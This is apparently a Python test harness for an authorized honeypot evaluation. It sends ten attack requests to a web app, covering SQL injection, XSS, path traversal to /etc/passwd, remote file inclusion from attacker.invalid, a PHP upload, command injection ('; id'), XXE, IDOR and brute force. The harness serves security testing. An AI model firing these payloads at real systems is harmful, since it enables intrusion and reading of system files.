"""Contained HTTP interactions matching the ten Part 2 attack surfaces."""

from __future__ import annotations

from dataclasses import dataclass
import time
from urllib.parse import urlencode
from urllib.request import Request, urlopen
from uuid import uuid4


@dataclass(frozen=True)
class Scenario:
    id: str
    title: str
    vulnerability: str
    method: str
    path: str
    body: bytes | None = None
    content_type: str | None = None
    repeat: int = 1


@dataclass(frozen=True)
class ExerciseResult:
    scenario_id: str
    vulnerability: str
    status_codes: tuple[int, ...]
    elapsed_ms: float
    success: bool


def form(values: dict[str, str]) -> bytes:
    return urlencode(values).encode("utf-8")


def multipart(filename: str, content: bytes) -> tuple[bytes, str]:
    boundary = f"honeypot-{uuid4().hex}"
    body = (
        f"--{boundary}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"{filename}\"\r\n"
        "Content-Type: application/octet-stream\r\n\r\n"
    ).encode() + content + f"\r\n--{boundary}--\r\n".encode()
    return body, f"multipart/form-data; boundary={boundary}"


upload_body, upload_type = multipart("audit-shell.php", b"<?php echo 'contained'; ?>")

SCENARIOS = (
    Scenario("sqli", "SQL Injection", "sql_injection", "POST", "/auth/login", form({"username": "admin' OR '1'='1' --", "password": "audit"}), "application/x-www-form-urlencoded"),
    Scenario("brute", "Brute force", "brute_force", "POST", "/auth/login", form({"username": "audit-user", "password": "wrong"}), "application/x-www-form-urlencoded", 5),
    Scenario("reflected-xss", "Reflected XSS", "reflected_xss", "GET", "/tra-cuu?" + urlencode({"q": "<svg onload=document.body.dataset.audit=1>"})),
    Scenario("stored-xss", "Stored XSS", "stored_xss", "POST", "/gop-y", form({"author": "audit", "body": "<script>document.body.dataset.audit=1</script>"}), "application/x-www-form-urlencoded"),
    Scenario("traversal", "Path traversal", "path_traversal", "GET", "/download?" + urlencode({"file": "../../../../etc/passwd"})),
    Scenario("idor", "IDOR", "idor", "GET", "/ho-so/1003"),
    Scenario("rfi", "Remote file inclusion", "remote_file_inclusion", "GET", "/tich-hop?" + urlencode({"url": "https://attacker.invalid/module.txt"})),
    Scenario("upload", "Unrestricted upload", "unrestricted_file_upload", "POST", "/upload", upload_body, upload_type),
    Scenario("command", "Command injection", "command_injection", "GET", "/diagnostics?" + urlencode({"host": "127.0.0.1; id"})),
    Scenario("xxe", "XML external entity", "xxe", "POST", "/xml/import", form({"xml": "<!DOCTYPE x [<!ENTITY e SYSTEM 'file:///etc/passwd'>]><x>&e;</x>"}), "application/x-www-form-urlencoded"),
)


def execute_scenario(base_url: str, scenario: Scenario, timeout: float = 10) -> ExerciseResult:
    started = time.perf_counter()
    statuses = []
    for _ in range(scenario.repeat):
        headers = {"User-Agent": "Honeypot-Authorized-Evaluation/1.0"}
        if scenario.content_type:
            headers["Content-Type"] = scenario.content_type
        request = Request(base_url.rstrip("/") + scenario.path, data=scenario.body, headers=headers, method=scenario.method)
        with urlopen(request, timeout=timeout) as response:
            statuses.append(response.status)
            response.read()
    elapsed_ms = (time.perf_counter() - started) * 1000
    return ExerciseResult(
        scenario_id=scenario.id,
        vulnerability=scenario.vulnerability,
        status_codes=tuple(statuses),
        elapsed_ms=elapsed_ms,
        success=all(200 <= status < 400 for status in statuses),
    )
